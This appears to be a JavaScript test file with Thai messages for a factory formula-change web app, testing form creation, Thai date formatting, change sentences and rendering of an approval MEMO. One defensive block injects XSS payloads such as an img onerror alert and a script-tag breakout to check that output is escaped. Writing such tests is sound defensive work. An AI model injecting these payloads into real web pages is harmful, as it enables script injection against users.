    addTextItem: () => mkItem("text"), addSectionHeaderItem: () => { const it = chain({ kind: "section" }); items.push(it); return it; },
    setDestination(t, id) { F.sheets.push(Object.assign(mkSheet("การตอบแบบฟอร์ม 1", [HEAD]), { formUrl: "https://forms.test/e/FORM1" })); return form; } });
  F.g.FormApp = { create: (t) => { formsMade.push(t); return form; }, DestinationType: { SPREADSHEET: 1 },
                  createTextValidation: () => chain({ build: () => ({}) }) };
  const out = F.g.makeFormulaForm();
  assert.ok(/ลิงก์กรอก: https:\/\/forms\.test\/p/.test(out) && /ตัวเลือกเครื่อง 2 เครื่อง/.test(out), "สรุปมีลิงก์ฟอร์ม และตัวเลือกเครื่องเฉพาะเครื่องผสม: " + out);
  assert.strictEqual(formsMade.length, 1);
  assert.ok(F.ss.getSheetByName("เปลี่ยนสูตร"), "แท็บคำตอบถูกเปลี่ยนชื่อเป็น เปลี่ยนสูตร ให้เอง");
  assert.strictEqual(F.ss.getSheetByName("ทะเบียนฟอร์ม").data.length, 2, "ลงทะเบียนฟอร์มไว้ (ไม่กลายเป็นใบกำพร้า)");
  const again = F.g.makeFormulaForm();
  assert.ok(/มีฟอร์มแล้ว/.test(again) && formsMade.length === 1, "รันซ้ำไม่สร้างฟอร์มซ้ำ");
  F.g.machines_ = () => [];
  const F2 = mkEnv("2026-11-28"); F2.g.machines_ = () => [];
  assert.throws(() => F2.g.makeFormulaForm(), /ไม่มีเครื่องจักรในทะเบียน/);
}

// ═══ เปลี่ยนสูตรผลิต (หน้าเว็บ): ประโยค/ตาราง/MEMO A4 — ตัดฟังก์ชันจริงจาก app.html มารัน ═══
{
  const html = fs.readFileSync("gas/app.html", "utf8");
  const src = html.slice(html.indexOf("const FX = { data: null"), html.indexOf("const fxFind = "));
  assert.ok(src.length > 2500 && src.includes("function formulaMemoHtml"), "ไม่พบบล็อกตัวสร้าง MEMO");
  const ctx = vm.createContext({ esc: (x) => String(x == null ? "" : x).replace(/[&<>"]/g, (c) => ({ "&": "&amp;", "<": "&lt;", ">": "&gt;", '"': "&quot;" }[c])) });
  vm.runInContext(src + "\nthis.api = { fxThDate, fxLine, fxSentence, fxSummary, formulaMemoHtml };", ctx);
  const A = ctx.api, J = (o) => JSON.parse(JSON.stringify(o));

  // วันที่แบบ MEMO เดิม: "6 สิงหาคม 69"
  assert.strictEqual(A.fxThDate("2026-08-06"), "6 สิงหาคม 69");
  assert.strictEqual(A.fxThDate("2026-11-28T03:00:00.000Z"), "28 พฤศจิกายน 69");
  assert.strictEqual(A.fxThDate("2027-01-05"), "5 มกราคม 70", "ข้ามปี พ.ศ. 2 หลัก");
  assert.deepStrictEqual(["", null, "2026-13-01", "abc"].map(A.fxThDate), ["", "", "", ""], "ว่าง/เดือนเพี้ยน = ว่าง ไม่ขึ้น undefined");

  // ชนิดการเปลี่ยน
  const kinds = [[19, 25], [30, 28.5], [5, 5], ["", 2], [3, ""], ["ไม่เกิน 5", 6], ["x", "x"]].map(([a, b]) => A.fxLine({ from: a, to: b }).kind);
  assert.deepStrictEqual(J(kinds), ["up", "down", "same", "new", "drop", "text", "same"]);
  assert.strictEqual(A.fxLine({ from: 0.1, to: 0.3 }).delta, 0.2, "ผลต่างทศนิยมปัดสองตำแหน่ง ไม่ขึ้น 0.19999999999999998");

  // ประโยค — ตรงกับตัวอย่าง "recycle จากเดิม 19% เพิ่มขึ้นเป็น 25%"
  assert.strictEqual(A.fxSentence([{ name: "recycle", from: 19, to: 25 }], "%"), "recycle จากเดิม 19% เพิ่มขึ้นเป็น 25%");
  assert.strictEqual(A.fxSentence([{ name: "recycle", from: 19, to: 25 }, { name: "CaCO3", from: 30, to: 28.5 }], "%"), "recycle จากเดิม 19% เพิ่มขึ้นเป็น 25% และ CaCO3 จากเดิม 30% ลดลงเป็น 28.5%");
  assert.strictEqual(A.fxSentence([{ name: "A", from: 1, to: 2 }, { name: "B", from: 3, to: 4 }, { name: "C", from: 6, to: 5 }], "%"), "A จากเดิม 1% เพิ่มขึ้นเป็น 2%, B จากเดิม 3% เพิ่มขึ้นเป็น 4% และ C จากเดิม 6% ลดลงเป็น 5%");
  assert.strictEqual(A.fxSentence([{ name: "ผงสี", from: "", to: 2 }, { name: "สารเก่า", from: 1.5, to: "" }], "กก./แบตช์"), "เพิ่ม ผงสี ในสูตรที่ 2 กก./แบตช์ และ เลิกใช้ สารเก่า (เดิม 1.5 กก./แบตช์)", "หน่วยที่ไม่ใช่ % มีเว้นวรรค");
  assert.strictEqual(A.fxSentence([{ name: "X", from: 5, to: 5 }], "%"), "ปรับสูตรการผลิต", "ไม่มีตัวที่เปลี่ยนจริง → ข้อความกลาง ไม่ว่าง");
  assert.strictEqual(A.fxSummary({ unit: "%", lines: [{ name: "recycle", from: 19, to: 25 }, { name: "CaCO3", from: 30, to: 28.5 }, { name: "PVC", from: 40, to: 41 }, { name: "คงที่", from: 1, to: 1 }] }), "recycle 19→25% · CaCO3 30→28.5% +1", "สรุปสั้น: 2 รายการแรก + จำนวนที่เหลือ · ตัวที่ไม่เปลี่ยนไม่นับ");

  // MEMO A4
  const memo = { no: "MEMO-สูตร-69-007", snap: { machine: "Hot and cold mixer 2", who: "ช่างอทิป", product: "SPC Click lock", start: "2026-12-01", unit: "%", reason: "ลดต้นทุนวัตถุดิบ",
    impact: "ติดตามค่า Impact", lines: [{ name: "recycle", from: 19, to: 25 }, { name: "CaCO3", from: 30, to: 30 }], issuedAt: "2026-08-06", issuedBy: "หัวหน้าบี",
    cfg: { to: "ผจก.โรงงาน และ ฝ่ายบริหาร", cc: "หัวหน้าแผนกควบคุมคุณภาพ", approver1: "ผจก.โรงงาน", approver2: "ผู้บริหาร", company: "ACME CO.,LTD." } } };
  const h = A.formulaMemoHtml(memo, "data:image/png;base64,AAAA");
  const need = ["MEMO-สูตร-69-007", ">MEMO<", "ขอปรับเปลี่ยนสูตรการผลิต · Hot and cold mixer 2 · SPC Click lock", "ผจก.โรงงาน และ ฝ่ายบริหาร", "หัวหน้าแผนกควบคุมคุณภาพ", "6 สิงหาคม 69",
    "สูตรการผลิตใหม่", "recycle จากเดิม 19% เพิ่มขึ้นเป็น 25%", "จุดประสงค์เพื่อ ลดต้นทุนวัตถุดิบ", "ข้อควรระวัง/ผลกระทบ: ติดตามค่า Impact", "กำหนดเริ่มใช้สูตรใหม่ 1 ธันวาคม 69",
    "พิจารณาเพื่อปรับเปลี่ยนสูตรการผลิต", "จึงเรียนมาเพื่อทราบและโปรดอนุมัติ", "ACME CO.,LTD.", 'class="fmemo-logo"', "▲ 6", "เท่าเดิม", "(ช่างอทิป)", "(หัวหน้าบี)"];
  need.forEach((t) => assert.ok(h.includes(t), "MEMO ต้องมี: " + t));
  assert.strictEqual((h.match(/class="fmemo-sig"/g) || []).length, 4, "ช่องเซ็น 4 ช่อง");
  assert.deepStrictEqual((h.match(/<b>(ผู้อนุมัติ|ผู้ขออนุมัติ)<\/b>/g) || []).map((x) => x.replace(/<\/?b>/g, "")), ["ผู้อนุมัติ", "ผู้อนุมัติ", "ผู้ขออนุมัติ", "ผู้ขออนุมัติ"], "ผู้อนุมัติ 2 · ผู้ขออนุมัติ 2 ตามตัวอย่าง");
  assert.ok(h.indexOf("ผจก.โรงงาน</div>") > 0 && h.includes(">ผู้บริหาร</div>"), "ตำแหน่งผู้อนุมัติมาจากค่าตั้งต้นที่ถ่ายไว้");
  assert.ok(!A.formulaMemoHtml(memo, "").includes("fmemo-logo"), "ไม่มีโลโก้ = ไม่วาดรูปเปล่า");
  // ข้อความจากช่างถูก escape — ฟอร์มเปิดให้ช่างพิมพ์อะไรก็ได้
  const evil = J(memo); evil.snap.reason = '<img src=x onerror="alert(1)">'; evil.snap.lines[0].name = "<b>x</b>"; evil.snap.machine = '"><script>';
  const he = A.formulaMemoHtml(evil, "");
  assert.ok(!/<img src=x|<script>|<b>x<\/b>/.test(he) && he.includes("&lt;img src=x"), "ข้อความช่างถูก escape ในเอกสาร");
}

Promise.all(PENDING).then(() => console.log("OK — ผ่านทั้งหมด"), (e) => { console.error(e); process.exit(1); });
